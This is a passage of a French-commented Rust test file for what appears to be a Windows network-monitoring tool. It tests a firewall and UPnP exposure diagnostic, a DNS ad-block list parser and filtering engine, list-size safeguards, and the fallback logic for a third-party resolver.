    if let Some(p) = crate::natif::compte_rendu_systeme("deR4Tizer-nettoyage", "essai") {
        let n = p.file_name().unwrap().to_string_lossy().to_string();
        let proprietaire = crate::natif::lire_securite(&p).map(|s| s.proprietaire);
        let _ = std::fs::remove_file(&p);
        assert!(nom(&n), "{n}");
        assert!(!crate::natif::est_systeme() || proprietaire.as_deref() == Some(sy));
    }
    // Câblage : au début de --nettoyer, avant le compte rendu de cette désinstallation
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    let net = &m[m.find("pub fn nettoyer() {").unwrap()..];
    let net = &net[..net.find("\n}\n").unwrap()];
    assert!(net.find("natif::retirer_comptes_rendus_systeme()").unwrap() < net.find("compte_rendu_nettoyage(&texte);").unwrap());
}


// ------------------------------------------------------------ diagnostic d'exposition (U5c-1)

fn entrees_diag() -> crate::parefeu::EntreesDiagnostic {
    crate::parefeu::EntreesDiagnostic {
        adresses: vec![],
        journal_actif: true,
        acceptees: 0,
        bloquees: 0,
        upnp_texte: "3 redirection(s) sur la box, dont 0 vers ce PC".into(),
        reseau_frais: true,
        redirections_vers_pc: 0,
        parefeu: Some(crate::parefeu::EtatParefeuWindows { profils: vec!["privé".into()], desactive: vec![], entrant_autorise: vec![] }),
    }
}

fn etat_de(d: &crate::parefeu::Diagnostic, piste: &str) -> String {
    d.constats.iter().find(|c| c.piste == piste).map(|c| c.etat.clone()).unwrap_or_default()
}

#[test]
fn diagnostic_tout_verifie_rien_releve_jamais_protege() {
    let d = crate::parefeu::diagnostiquer(&entrees_diag());
    assert_eq!(d.verdict, "rien_releve");
    assert!(d.constats.iter().all(|c| c.etat == "pas_constate"), "{:?}", d.constats);
    assert!(d.constats.iter().all(|c| !c.texte.contains("protégé") && !c.texte.contains("non exposé")));
}

#[test]
fn diagnostic_ipv6_globale_seule_a_surveiller_pas_exposee() {
    let mut e = entrees_diag();
    e.adresses = vec!["2001:db8::5 (Ethernet)".into()];
    let d = crate::parefeu::diagnostiquer(&e);
    assert_eq!(d.verdict, "a_surveiller");
    assert_eq!(etat_de(&d, "adresse_ipv6"), "constate");
    assert_eq!(etat_de(&d, "adresse_ipv4"), "pas_constate");
}

#[test]
fn diagnostic_ipv4_publique_ou_paquet_accepte_expose() {
    let mut e = entrees_diag();
    e.adresses = vec!["203.0.113.7 (Ethernet)".into()];
    assert_eq!(crate::parefeu::diagnostiquer(&e).verdict, "expose");
    let mut e = entrees_diag();
    e.acceptees = 2;
    assert_eq!(crate::parefeu::diagnostiquer(&e).verdict, "expose");
}

#[test]
fn diagnostic_bloque_seul_a_surveiller() {
    let mut e = entrees_diag();
    e.bloquees = 4;
    let d = crate::parefeu::diagnostiquer(&e);
    assert_eq!(d.verdict, "a_surveiller");
    assert_eq!(etat_de(&d, "paquets_bloques"), "constate");
}

#[test]
fn diagnostic_journal_inactif_jamais_rien_releve() {
    let mut e = entrees_diag();
    e.journal_actif = false;
    e.acceptees = 3; // ignorées : le journal ne les voit pas
    let d = crate::parefeu::diagnostiquer(&e);
    assert_eq!(d.verdict, "rien_releve_incomplet");
    assert_eq!(etat_de(&d, "paquets_acceptes"), "non_verifie");
}

#[test]
fn diagnostic_upnp_non_verifie_ancien_ou_en_echec() {
    for (texte, frais) in [("", true), ("3 redirection(s) sur la box, dont 1 vers ce PC", false), ("aucune box UPnP ne répond (UPnP désactivé ou absent)", true)] {
        let mut e = entrees_diag();
        e.upnp_texte = texte.into();
        e.reseau_frais = frais;
        e.redirections_vers_pc = 1; // une ancienne liste ne compte pas
        let d = crate::parefeu::diagnostiquer(&e);
        assert_eq!(etat_de(&d, "upnp"), "non_verifie", "{texte}");
        assert_eq!(d.verdict, "rien_releve_incomplet", "{texte}");
    }
    let mut e = entrees_diag();
    e.upnp_texte = "3 redirection(s) sur la box, dont 1 vers ce PC".into();
    e.redirections_vers_pc = 1;
    assert_eq!(crate::parefeu::diagnostiquer(&e).verdict, "expose");
}

#[test]
fn diagnostic_parefeu_illisible_desactive_ou_ouvert() {
    let mut e = entrees_diag();
    e.parefeu = None;
    let d = crate::parefeu::diagnostiquer(&e);
    assert_eq!((d.verdict.as_str(), etat_de(&d, "parefeu").as_str()), ("rien_releve_incomplet", "non_verifie"));
    let mut e = entrees_diag();
    e.parefeu = Some(crate::parefeu::EtatParefeuWindows { profils: vec!["public".into()], desactive: vec!["public".into()], entrant_autorise: vec![] });
    assert_eq!(crate::parefeu::diagnostiquer(&e).verdict, "a_surveiller");
    let mut e = entrees_diag();
    e.parefeu = Some(crate::parefeu::EtatParefeuWindows { profils: vec!["privé".into()], desactive: vec![], entrant_autorise: vec!["privé".into()] });
    assert_eq!(crate::parefeu::diagnostiquer(&e).verdict, "a_surveiller");
}

#[test]
fn diagnostic_textes_bornes_sans_controle() {
    let mut e = entrees_diag();
    e.upnp_texte = format!("erreur\r\n\u{1b}[31m{}", "x".repeat(10_000));
    let d = crate::parefeu::diagnostiquer(&e);
    assert!(d.constats.iter().all(|c| c.texte.chars().count() <= 200 && !c.texte.chars().any(|x| x.is_control())));
}

#[test]
fn diagnostic_etat_ancien_relu() {
    // Un etat.json écrit avant U5c-1 (sans Diagnostic) se relit avec un diagnostic vide
    let x: crate::parefeu::Exposition = serde_json::from_str(r#"{"Exposee":false,"Raisons":[],"Base":"b"}"#).unwrap();
    assert_eq!(x.diagnostic, crate::parefeu::Diagnostic::default());
}

#[test]
fn structure_diagnostic_lecture_seule() {
    // Le diagnostic ne parle ni au réseau ni à la box, et n'écrit rien dans le pare-feu
    let src = include_str!("parefeu.rs");
    let debut = src.find("// ------------------------------------------------------------ diagnostic d'exposition").unwrap();
    let fin = src.find("// ------------------------------------------------------------ adresses").unwrap();
    let code = &src[debut..fin];
    for interdit in ["TcpStream", "UdpSocket", "upnp::", ".put_", ".Add(", ".Remove(", "set_FirewallEnabled", "put_DefaultInboundAction"] {
        assert!(!code.contains(interdit), "{interdit}");
    }
}

#[test]
fn structure_lecture_parefeu_hors_verrou() {
    // La lecture du pare-feu part sur un fil et n'est jamais attendue par le moniteur (S148-01, préalable de #148)
    // Fins de ligne normalisées : une copie Windows ordinaire est extraite en CRLF (relecture de #148, D2)
    let moniteur = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(!moniteur.contains("etat_parefeu_windows"));
    assert_eq!(moniteur.matches("parefeu::relancer_lecture_parefeu();").count(), 1);
    assert!(moniteur.contains("if parefeu::lecture_a_relancer() {\n            parefeu::relancer_lecture_parefeu();"), "au premier passage puis selon l'âge de la dernière lecture (S150-01)");
    assert!(moniteur.contains("parefeu: parefeu::etat_parefeu_courant(),"));
    let parefeu = include_str!("parefeu.rs").replace("\r\n", "\n");
    assert!(parefeu.contains("\nfn etat_parefeu_windows() -> Option<EtatParefeuWindows>"), "la lecture COM reste privée");
    assert!(parefeu.contains("if LECTURE_PAREFEU.swap(true, SeqCst) {\n        return;\n    }\n    std::thread::spawn("), "une lecture à la fois, sur un fil");
}

#[test]
fn lecture_parefeu_trop_ancienne_non_verifiee() {
    assert!(crate::parefeu::lecture_fraiche(std::time::Duration::from_secs(60)));
    assert!(crate::parefeu::lecture_fraiche(std::time::Duration::from_secs(900)));
    assert!(!crate::parefeu::lecture_fraiche(std::time::Duration::from_secs(901)));
    // Relance selon l'âge (S150-01) : jamais lue, ou plus de 5 min ; une lecture de 5 min reste fraîche 10 min encore
    assert!(crate::parefeu::lecture_a_relancer_selon(None));
    assert!(!crate::parefeu::lecture_a_relancer_selon(Some(std::time::Duration::from_secs(299))));
    assert!(crate::parefeu::lecture_a_relancer_selon(Some(std::time::Duration::from_secs(300))));
}

#[test]
fn exposee_selon_verdict_ipv6_et_bloque_seuls_pas_exposes() {
    // Q2 (mainteneur, 2026-11-10) : IPv6 globale seule et sources bloquées seules ne donnent plus « PC exposé »
    let mut e = entrees_diag();
    e.adresses = vec!["2001:db8::5 (Ethernet)".into()];
    e.bloquees = 3;
    assert!(!crate::parefeu::exposee_selon(&crate::parefeu::diagnostiquer(&e)));
    let mut e = entrees_diag();
    e.acceptees = 1;
    assert!(crate::parefeu::exposee_selon(&crate::parefeu::diagnostiquer(&e)));
    assert!(include_str!("moniteur.rs").contains("self.exposition.exposee = parefeu::exposee_selon(&self.exposition.diagnostic);"));
}

#[test]
fn diagnostic_upnp_ancien_cite_la_derniere_liste() {
    // Audit de #149, S149-02 : une redirection vue par une vérification ancienne est dite, sans mettre « exposé »
    let mut e = entrees_diag();
    e.reseau_frais = false;
    e.upnp_texte = "3 redirection(s) sur la box, dont 1 vers ce PC".into();
    e.redirections_vers_pc = 1;
    let d = crate::parefeu::diagnostiquer(&e);
    let c = d.constats.iter().find(|c| c.piste == "upnp").unwrap();
    assert_eq!(c.etat, "non_verifie");
    assert!(c.texte.contains("dernière liste connue : 1 redirection(s) vers ce PC"), "{}", c.texte);
    assert_ne!(d.verdict, "expose");
}

// ------------------------------------------------------------ phase 7, PR 7.2 : moteur de filtrage (aucun effet réseau)

fn liste_filtrage(texte: &str, f: &crate::filtrage::Filtrage) -> crate::filtrage::ListeLue {
    crate::filtrage::lire_liste(texte, f.protection())
}

/// Domaine et parents : `a.b.pub.test` bloqué par `pub.test` ; jamais le domaine de premier niveau seul ; un nom
/// allongé d'étiquettes reste bloqué (parents les plus courts) ; catégorie inactive : relayé
#[test]
fn filtrage_parent_bloque() {
    use crate::filtrage::{Categorie, Filtrage, Verdict};
    let mut f = Filtrage::nouveau(&[]);
    let l = liste_filtrage("||pub.test^\n", &f);
    assert!(f.ajouter("Essai", Categorie::Publicite, l));
    let bloque = |n: &str| f.decider(n, &[Categorie::Publicite]);
    assert_eq!(bloque("a.b.pub.test"), Verdict::Bloque { categorie: Categorie::Publicite, liste: "Essai".into() });
    assert_eq!(bloque("PUB.test."), Verdict::Bloque { categorie: Categorie::Publicite, liste: "Essai".into() });
    assert_eq!(bloque("test"), Verdict::Relaye, "domaine de premier niveau seul");
    assert_eq!(bloque("autre.test"), Verdict::Relaye);
    assert_eq!(bloque("pubXtest"), Verdict::Relaye);
    let long = format!("{}pub.test", "x.".repeat(40));
    assert!(matches!(bloque(&long), Verdict::Bloque { .. }), "nom allongé : {long}");
    assert_eq!(f.decider("a.pub.test", &[]), Verdict::Relaye, "aucune catégorie active");
    assert_eq!(f.decider("a.pub.test", &[Categorie::Securite]), Verdict::Relaye, "autre catégorie");
    assert!(crate::filtrage::noms_a_chercher(&long).len() <= crate::filtrage::MAX_RECHERCHES);
    assert_eq!(crate::filtrage::noms_a_chercher("a.b.pub.test"), vec!["a.b.pub.test", "b.pub.test", "pub.test"]);
}

/// Constat C-12 (audit du 2026-11-23) : un nom dont une étiquette est refusée par `nom_domaine_valide` est jugé comme
/// son parent valide le plus long : le domaine bloqué le reste, la protection et les autorisations aussi ; sans parent
/// valide, relayé
#[test]
fn filtrage_etiquette_invalide_parent_bloque() {
    use crate::filtrage::{parent_valide, Categorie, Filtrage, Verdict};
    let mut f = Filtrage::nouveau(&[]);
    let l = liste_filtrage("||pub.test^
", &f);
    assert!(f.ajouter("Essai", Categorie::Publicite, l));
    f.autoriser(&["ok.pub.test".to_string()]);
    let bloque = Verdict::Bloque { categorie: Categorie::Publicite, liste: "Essai".into() };
    let juge = |n: &str| f.decider(n, &[Categorie::Publicite]);
    for nom in ["x!y.pub.test", "a\u{FFFD}b.pub.test", "-a.pub.test", "a-.b.pub.test", "a*.pub.test"] {
        assert_eq!(juge(nom), bloque, "{nom:?}");
    }
    assert_eq!(juge(&format!("{}.pub.test", "x".repeat(64))), bloque, "étiquette de plus de 63 caractères");
    assert_eq!(juge("x!.ok.pub.test"), Verdict::Autorise, "autorisation du parent");
    assert_eq!(juge("x!.www.msftconnecttest.com"), Verdict::Protege, "protection du parent");
    assert_eq!(juge("x!.autre.test"), Verdict::Relaye);
    assert_eq!(juge("pub.t!st"), Verdict::Relaye, "aucun parent valide");
    assert_eq!(juge("x!.co.uk"), Verdict::Relaye, "suffixe public seul : jamais un domaine");
    assert_eq!(parent_valide("x!y.a.pub.test").as_deref(), Some("a.pub.test"), "le plus long");
    assert_eq!(parent_valide("pub.test"), None, "nom sans parent de deux étiquettes");
}

/// Liste de protection : jamais bloquée, sous-domaines compris, même présente dans une liste (ignorée et comptée) ;
/// hôtes de la configuration (remontée, mise à jour) protégés aussi
#[test]
fn filtrage_protection_prime() {
    use crate::filtrage::{Categorie, Filtrage, Verdict};
    let mut f = Filtrage::nouveau(&["ntfy.exemple.test".to_string()]);
    let l = liste_filtrage("||windowsupdate.com^\n0.0.0.0 x.windowsupdate.com\nwww.msftconnecttest.com\n||ntfy.exemple.test^\n||pub.test^\n", &f);
    assert_eq!(l.compte.proteges_ignores, 4, "{:?}", l.compte);
    assert_eq!(l.compte.entrees, 1);
    assert!(f.ajouter("Essai", Categorie::Securite, l));
    for n in ["windowsupdate.com", "a.x.windowsupdate.com", "www.msftconnecttest.com", "ntfy.exemple.test", "time.windows.com"] {
        assert_eq!(f.decider(n, &[Categorie::Securite, Categorie::Publicite]), Verdict::Protege, "{n}");
    }
    assert!(matches!(f.decider("pub.test", &[Categorie::Securite]), Verdict::Bloque { .. }));
    assert_eq!(crate::filtrage::hote_d_url("https://ntfy.exemple.test:8443/sujet?x=1").as_deref(), Some("ntfy.exemple.test"));
    assert_eq!(crate::filtrage::hote_d_url("http://ntfy.exemple.test/"), None, "https seulement");
    assert_eq!(crate::filtrage::hote_d_url("https://192.0.2.1/"), None, "adresse IP : rien à protéger par le nom");
}

/// Autorisation de l'utilisateur : jamais bloqué, sous-domaines compris ; une exception `@@` d'une liste ne lève que
/// les blocages de sa catégorie
#[test]
fn filtrage_autorisation_prime() {
    use crate::filtrage::{Categorie, Filtrage, Verdict};
    let mut f = Filtrage::nouveau(&[]);
    let l = liste_filtrage("||mal.test^\n", &f);
    assert!(f.ajouter("Sécurité", Categorie::Securite, l));
    let l = liste_filtrage("||pisteur.test^\n@@||ok.pisteur.test^\n@@||mal.test^\n", &f);
    assert!(f.ajouter("Pub", Categorie::Publicite, l));
    let toutes = [Categorie::Securite, Categorie::Publicite];
    assert_eq!(f.decider("ok.pisteur.test", &toutes), Verdict::Autorise);
    assert_eq!(f.decider("a.ok.pisteur.test", &toutes), Verdict::Autorise);
    assert!(matches!(f.decider("x.pisteur.test", &toutes), Verdict::Bloque { categorie: Categorie::Publicite, .. }));
    assert!(matches!(f.decider("mal.test", &toutes), Verdict::Bloque { categorie: Categorie::Securite, .. }),
        "l'exception d'une liste de publicité ne lève pas un blocage de sécurité");
    f.autoriser(&["pisteur.test".to_string(), "mal.test".to_string(), "invalide".to_string()]);
    assert_eq!(f.decider("x.pisteur.test", &toutes), Verdict::Autorise);
    assert_eq!(f.decider("mal.test", &toutes), Verdict::Autorise, "l'utilisateur prime sur toute liste");
    f.autoriser(&[]);
    assert!(matches!(f.decider("x.pisteur.test", &toutes), Verdict::Bloque { .. }), "autorisation retirée");
}

/// Sous-ensemble accepté : hosts, domaine seul, `||d^`, `@@||d^` ; toute autre règle écartée et comptée
#[test]
fn filtrage_adblock_sous_ensemble() {
    use crate::filtrage::{analyser_ligne, Ligne};
    let b = |d: &str| Ligne::Bloque(d.to_string());
    assert_eq!(analyser_ligne("||pub.test^"), b("pub.test"));
    assert_eq!(analyser_ligne("  ||Pub.Test^  "), b("pub.test"));
    assert_eq!(analyser_ligne("@@||ok.pub.test^"), Ligne::Exception("ok.pub.test".into()));
    assert_eq!(analyser_ligne("0.0.0.0 pub.test"), b("pub.test"));
    assert_eq!(analyser_ligne("127.0.0.1\tpub.test # commentaire"), b("pub.test"));
    assert_eq!(analyser_ligne(":: pub.test"), b("pub.test"));
    assert_eq!(analyser_ligne("pub.test"), b("pub.test"));
    assert_eq!(analyser_ligne("xn--rvolution-c4a.test"), b("xn--rvolution-c4a.test"));
    for ecartee in ["||pub.test^$third-party", "||pub.test/chemin^", "/banniere/", "##.pub", "pub.test##.encart",
        "example.test#@#.pub", "||pub.test^|", "|https://pub.test/", "||*.pub.test^", "/^regex$/", "@@||pub.test^$document",
        "0.0.0.0 localhost", "0.0.0.0 0.0.0.0", "révolution.test", "pub..test", "a b c", "||test^", "||192.0.2.1^", "||x.in-addr.arpa^"] {
        assert_eq!(analyser_ligne(ecartee), Ligne::Ecartee, "{ecartee:?}");
    }
    for ignoree in ["", "   ", "! Titre : EasyPrivacy", "# commentaire hosts", "[Adblock Plus 2.0]"] {
        assert_eq!(analyser_ligne(ignoree), Ligne::Ignoree, "{ignoree:?}");
    }
    let f = crate::filtrage::Filtrage::nouveau(&[]);
    let l = liste_filtrage("! en-tête\n||a.test^\n||a.test^\n||b.test^$image\n@@||c.test^\n##.pub\nd.test\n", &f);
    assert_eq!(l.compte, crate::filtrage::Compte { entrees: 2, exceptions: 1, ecartees: 2, proteges_ignores: 0 });
}

/// Garde-fou du remplacement : vide, effondrée (moins de la moitié) ou explosée (plus du double) : refusée, copie
/// précédente gardée
#[test]
fn filtrage_liste_effondree_refusee() {
    use crate::filtrage::{remplacement_admis, MAX_ENTREES_LISTE};
    assert!(!remplacement_admis(1000, 499, &[]), "effondrée");
    assert!(remplacement_admis(1000, 500, &[]));
    assert!(remplacement_admis(1000, 2000, &[]));
    assert!(!remplacement_admis(1000, 2001, &[]), "explosée");
    assert!(!remplacement_admis(1000, 0, &[]), "vide");
    assert!(!remplacement_admis(0, 0, &[]), "vide sans copie précédente");
    assert!(remplacement_admis(0, 5, &[]), "première copie");
    assert!(remplacement_admis(MAX_ENTREES_LISTE, MAX_ENTREES_LISTE, &[]), "au plafond");
    assert!(!remplacement_admis(usize::MAX, usize::MAX, &[usize::MAX, usize::MAX]), "pas de débordement, plafond");
}

/// Constat C-4 (audit du 2026-11-23) : le garde-fou n'est plus à sens unique. Plafond fixe vérifié avant de garder une
/// copie, premier téléchargement compris ; une copie gonflée admise n'enferme plus la liste : la liste saine est admise
/// après `CONCORDANTS` téléchargements refusés de suite qui donnent la même taille (à 10 % près), jamais sur des
/// tailles qui divergent
#[test]
fn filtrage_garde_fou_liste_gonflee() {
    use crate::filtrage::{remplacement_admis, CONCORDANTS, MAX_ENTREES_LISTE};
    assert_eq!(CONCORDANTS, 3);
    assert!(!remplacement_admis(0, MAX_ENTREES_LISTE + 1, &[]), "premier téléchargement gonflé : refusé");
    assert!(!remplacement_admis(MAX_ENTREES_LISTE, MAX_ENTREES_LISTE + 1, &[MAX_ENTREES_LISTE + 1; 3]), "au-delà du plafond : jamais");
    // Copie gardée gonflée (4000), liste saine (1000) : refusée deux fois, admise à la troisième
    assert!(!remplacement_admis(4000, 1000, &[]));
    assert!(!remplacement_admis(4000, 1010, &[1000]));
    assert!(remplacement_admis(4000, 990, &[1000, 1010]), "trois téléchargements concordants");
    assert!(remplacement_admis(4000, 990, &[3000, 1000, 1010]), "les deux derniers refus comptent");
    // Tailles qui divergent : toujours refusée
    assert!(!remplacement_admis(4000, 1000, &[1000, 1500]));
    assert!(!remplacement_admis(4000, 1000, &[700, 1000]));
    assert!(!remplacement_admis(1000, 5000, &[2600]), "un seul refus ne suffit pas");
    assert!(remplacement_admis(1000, 5000, &[5200, 4800]), "source vraiment agrandie : admise après trois téléchargements");
    // État des refus : oublié à la première copie admise, trois tailles au plus
    let src = include_str!("filtrage.rs");
    let t = &src[src.find("pub fn telecharger(").unwrap()..];
    let admis = &t[t.find("if remplacement_admis(ancienne, nouvelle, &refusees_de(s.nom))").expect("refus passés")..];
    assert!(admis.find("oublier_refus(s.nom)").unwrap() < admis.find("} else {").unwrap(), "refus oubliés à l'admission");
    assert!(admis.contains("noter_refus(s.nom, nouvelle)"));
    // Revue de #281 : une copie admise hors de sa fenêtre est publiée dans l'état du filtrage, pas seulement journalisée
    use crate::filtrage::{hors_fenetre, note_remplacement};
    assert!(hors_fenetre(4000, 990) && hors_fenetre(1000, 2001) && !hors_fenetre(1000, 500) && !hors_fenetre(1000, 2000) && !hors_fenetre(0, 5));
    let m = note_remplacement("2026-11-23 10:00", 4000, 990);
    assert!(m.contains("4000 → 990") && m.contains("3 téléchargements concordants") && m.starts_with("2026-11-23 10:00"), "{m}");
    let ok = &admis[..admis.find("} else {").unwrap()];
    assert!(ok.contains("hors_fenetre(ancienne, nouvelle)") && ok.contains("REMPLACEMENTS") && ok.contains("note_remplacement("));
    let p = &src[src.find("pub fn listes_publiees(").unwrap()..];
    assert!(p[..p.find("\n}").unwrap()].contains("remplacement: remplacement_de(nom)"), "publié dans filtrage-etat.json");
}

/// Constat C-11 (audit du 2026-11-23) : la taille d'un fichier de liste est contrôlée avant de le lire en entier (copie
/// téléchargée comme copie gardée) ; curl seul ne borne pas un envoi sans longueur annoncée
#[test]
fn filtrage_taille_controlee_avant_lecture() {
    use crate::filtrage::{lire_liste_bornee, taille_admise, MAX_OCTETS};
    assert!(taille_admise(MAX_OCTETS) && taille_admise(0) && !taille_admise(MAX_OCTETS + 1) && !taille_admise(u64::MAX));
    let d = std::env::temp_dir().join(format!("d4t-c11-{}", std::process::id()));
    let _ = std::fs::create_dir_all(&d);
    let petit = d.join("petit.txt");
    std::fs::write(&petit, "||pub.test^
").unwrap();
    assert_eq!(lire_liste_bornee(&petit).as_deref(), Some("||pub.test^
"), "témoin retenu");
    let gros = d.join("gros.txt");
    std::fs::File::create(&gros).unwrap().set_len(MAX_OCTETS + 1).unwrap();
    assert_eq!(lire_liste_bornee(&gros), None, "témoin écarté sans être lu");
    assert_eq!(lire_liste_bornee(&d.join("absent.txt")), None, "lecture impossible");
    let _ = std::fs::remove_dir_all(&d);
    let src = include_str!("filtrage.rs");
    let corps = &src[src.find("pub(crate) fn lire_liste_bornee(").unwrap()..];
    assert!(corps.find("taille_admise(").unwrap() < corps.find("lire_fichier_proprietaire(").unwrap(), "taille avant lecture");
    for f in ["fn entrees_du_fichier(", "pub fn charger("] {
        let c = &src[src.find(f).unwrap()..];
        let c = &c[..c.find("\n}").unwrap_or(c.len())];
        assert!(c.contains("lire_liste_bornee(") && !c.contains("lire_fichier_proprietaire("), "{f}");
    }
}

/// Total borné : une liste qui ferait dépasser `MAX_ENTREES` n'est pas chargée (rien n'est tronqué)
#[test]
fn filtrage_total_borne() {
    use crate::filtrage::{Categorie, Compte, Filtrage, ListeLue, MAX_ENTREES};
    let mut f = Filtrage::nouveau(&[]);
    let grande = ListeLue { bloques: (0..MAX_ENTREES as u64).collect(), exceptions: vec![], compte: Compte::default() };
    assert!(f.ajouter("Grande", Categorie::Publicite, grande));
    let une = ListeLue { bloques: vec![u64::MAX], exceptions: vec![], compte: Compte::default() };
    assert!(!f.ajouter("Une de trop", Categorie::Publicite, une));
    assert_eq!(f.total(), MAX_ENTREES);
    assert_eq!(f.bilan.len(), 1);
}

/// Rien sans catégorie active : aucune liste téléchargée (aucun accès réseau) ni chargée ; noms inconnus ignorés ;
/// aucune source de sécurité compilée (D7-2), et le bilan le dit
#[test]
fn filtrage_rien_sans_categorie() {
    use crate::filtrage::{categories_actives, resume, telecharger, Categorie, Filtrage, SOURCES};
    let mut c = crate::commun::Config::default();
    assert!(categories_actives(&c).is_empty());
    assert!(telecharger(&[], &[]).is_empty());
    assert!(resume(&[], &Filtrage::nouveau(&[])).contains("aucune catégorie active"));
    c.filtrage.categories = vec!["publicite".into(), "inconnue".into(), "publicite".into(), "securite".into()];
    assert_eq!(categories_actives(&c), vec![Categorie::Securite, Categorie::Publicite]);
    assert!(SOURCES.iter().all(|s| s.categorie == Categorie::Publicite && s.url.starts_with("https://")));
    let r = resume(&[Categorie::Securite], &Filtrage::nouveau(&[]));
    assert!(r.contains("aucune liste de sécurité retenue") && r.contains("aucun effet réseau"), "{r}");
    // Configuration : la clé Filtrage est connue (une clé de même nom à la casse près serait refusée, AUD6-03)
    let modele = serde_json::to_value(crate::commun::Config::default()).unwrap();
    assert!(modele.get("Filtrage").and_then(|f| f.get("Autorises")).is_some());
    let lue: crate::commun::Config = serde_json::from_str(r#"{"Filtrage":null}"#).unwrap();
    assert!(lue.filtrage.categories.is_empty());
}

/// Suffixe public de deux étiquettes : jamais un domaine de liste, ni une autorisation (audit de #160, S160-01) ; un
/// domaine enregistré sous ce suffixe reste bloquable
#[test]
fn filtrage_suffixe_public_ecarte() {
    use crate::filtrage::{analyser_ligne, normaliser, suffixe_public, Categorie, Filtrage, Ligne, Verdict};
    for s in ["co.uk", "gouv.fr", "com.br", "gov.uk", "ac.jp", "org.au", "net.nz"] {
        assert!(suffixe_public(s), "{s}");
        assert_eq!(normaliser(s), None, "{s}");
        assert_eq!(analyser_ligne(&format!("||{s}^")), Ligne::Ecartee, "{s}");
        assert_eq!(analyser_ligne(&format!("@@||{s}^")), Ligne::Ecartee, "{s}");
        assert_eq!(analyser_ligne(&format!("0.0.0.0 {s}")), Ligne::Ecartee, "{s}");
    }
    assert_eq!(analyser_ligne("||pub.co.uk^"), Ligne::Bloque("pub.co.uk".into()));
    assert!(!suffixe_public("exemple.fr") && !suffixe_public("co.exemple.fr"));
    let mut f = Filtrage::nouveau(&[]);
    let l = crate::filtrage::lire_liste("||gouv.fr^\n||pub.co.uk^\n", f.protection());
    assert_eq!((l.compte.entrees, l.compte.ecartees), (1, 1));
    assert!(f.ajouter("Essai", Categorie::Publicite, l));
    assert_eq!(f.decider("www.service.gouv.fr", &[Categorie::Publicite]), Verdict::Relaye);
    assert!(matches!(f.decider("a.pub.co.uk", &[Categorie::Publicite]), Verdict::Bloque { .. }));
    assert!(crate::validation::valider(&commande_json(r#"{"Action":"filtrageAutoriser","NomDns":"co.uk"}"#)).is_err());
}

/// Commandes filtrageAutoriser et filtrageRetirer : administrateurs seulement (comme toute commande), domaine validé
#[test]
fn filtrage_commandes_validees() {
    use crate::validation::{autorisee, valider, Client};
    assert!(valider(&commande_json(r#"{"Action":"filtrageEssai","Valeur":"on"}"#)).is_ok());
    assert!(valider(&commande_json(r#"{"Action":"filtrageEssai","Valeur":"off"}"#)).is_ok());
    assert!(valider(&commande_json(r#"{"Action":"filtrageEssai","Valeur":"toujours"}"#)).is_err());
    assert!(valider(&commande_json(r#"{"Action":"filtrageEssai"}"#)).is_err());
    assert!(!autorisee("filtrageEssai", Client::Autre));
    for a in ["filtrageAutoriser", "filtrageRetirer"] {
        assert!(autorisee(a, Client::Administrateur) && !autorisee(a, Client::Autre), "{a}");
        assert!(valider(&commande_json(&format!(r#"{{"Action":"{a}","NomDns":"ok.pub.test"}}"#))).is_ok(), "{a}");
        for mauvais in [r#""NomDns":"test""#, r#""NomDns":"révolution.test""#, r#""NomDns":"192.0.2.1""#, r#""NomDns":"""#, r#""Cible":"pub.test""#] {
            assert!(valider(&commande_json(&format!(r#"{{"Action":"{a}",{mauvais}}}"#))).is_err(), "{a} {mauvais}");
        }
    }
}

/// Parseur de listes : aucune panique, quelle que soit l'entrée
#[test]
fn filtrage_torturer() {
    let f = crate::filtrage::Filtrage::nouveau(&[]);
    torturer_texte("||pub.test^\n@@||ok.pub.test^\n0.0.0.0 x.test # c\n##.pub\n", &mut |t| {
        for l in t.lines() {
            let _ = crate::filtrage::analyser_ligne(l);
        }
        let _ = crate::filtrage::lire_liste(t, f.protection());
        let _ = crate::filtrage::noms_a_chercher(t);
        let _ = f.decider(t, &[crate::filtrage::Categorie::Publicite]);
    });
    // C-12 : parent d'un nom invalide
    torturer_texte("x!\u{FFFD}.a-.b.pub.test.", &mut |t| {
        let _ = crate::filtrage::parent_valide(t);
        let _ = f.decider(t, &[crate::filtrage::Categorie::Publicite]);
    });
}

// ------------------------------------------------------------ phase 7, PR 7.6 : résolveur tiers choisi (Quad9)

/// Repli au portail captif : tiers muet et réseau qui répond → réseau ; tiers qui répond de nouveau → tiers ; sans tiers
/// choisi, jamais de repli ; tiers muet et réseau muet → on garde (la dégradation ouverte s'en charge)
#[test]
fn amont_tiers_repli_portail() {
    use crate::filtrage::{amont_tiers_repli, Repli};
    assert_eq!(amont_tiers_repli(true, false, false, true), Repli::VersReseau);
    assert_eq!(amont_tiers_repli(true, false, false, false), Repli::Garder);
    assert_eq!(amont_tiers_repli(true, false, true, true), Repli::Garder);
    assert_eq!(amont_tiers_repli(true, true, true, false), Repli::VersTiers);
    assert_eq!(amont_tiers_repli(true, true, false, true), Repli::Garder);
    assert_eq!(amont_tiers_repli(false, false, false, true), Repli::Garder);
    assert_eq!(amont_tiers_repli(false, true, true, true), Repli::VersReseau, "tiers retiré pendant un repli : réseau");
}

/// Relecture de #167, D1 : la commande filtrageAmont prend le verrou des cartes ; la sonde relit la configuration sous
/// ce verrou et abandonne une décision prise sur un autre amont
#[test]
fn amont_tiers_cablage_sous_verrou() {
    let m = include_str!("moniteur.rs");
    let cmd = &m[m.find(r#""filtrageAmont" => {"#).unwrap()..];
    assert!(cmd[..cmd.find("self.config.filtrage.amont =").unwrap()].contains("verrou_cartes()"), "commande sous le verrou");
    let sonde = &m[m.find("fn demarrer_sonde_filtrage(").unwrap()..];
    let bascule = &sonde[sonde.find("if decision != crate::filtrage::Repli::Garder {").unwrap()..];
    let avant = &bascule[..bascule.find("REPLI_TIERS.store(").unwrap()];
    assert!(avant.contains("verrou_cartes()") && avant.contains(r#"commun::lire::<commun::Config>("config.json")"#) && avant.contains("let toujours"), "relecture et revérification sous le verrou");
    assert!(avant.contains("crate::dns_local::permanent_actif()") && avant.contains("RESTAURATION_EN_ATTENTE.load") && avant.contains("REPLI_TIERS.load(Ordering::Acquire) != en_repli"), "état revérifié (audit de #167, S167-01)");
    assert!(bascule.contains("Repli::VersReseau && tiers.is_some()"), "pas de repli sans tiers (S167-02)");
    let sans_tiers = &bascule[bascule.find("if tiers.is_none() {").expect("tiers retiré pendant un repli (R-v2-1)")..];
    let sans_tiers = &sans_tiers[..sans_tiers.find("continue;").unwrap()];
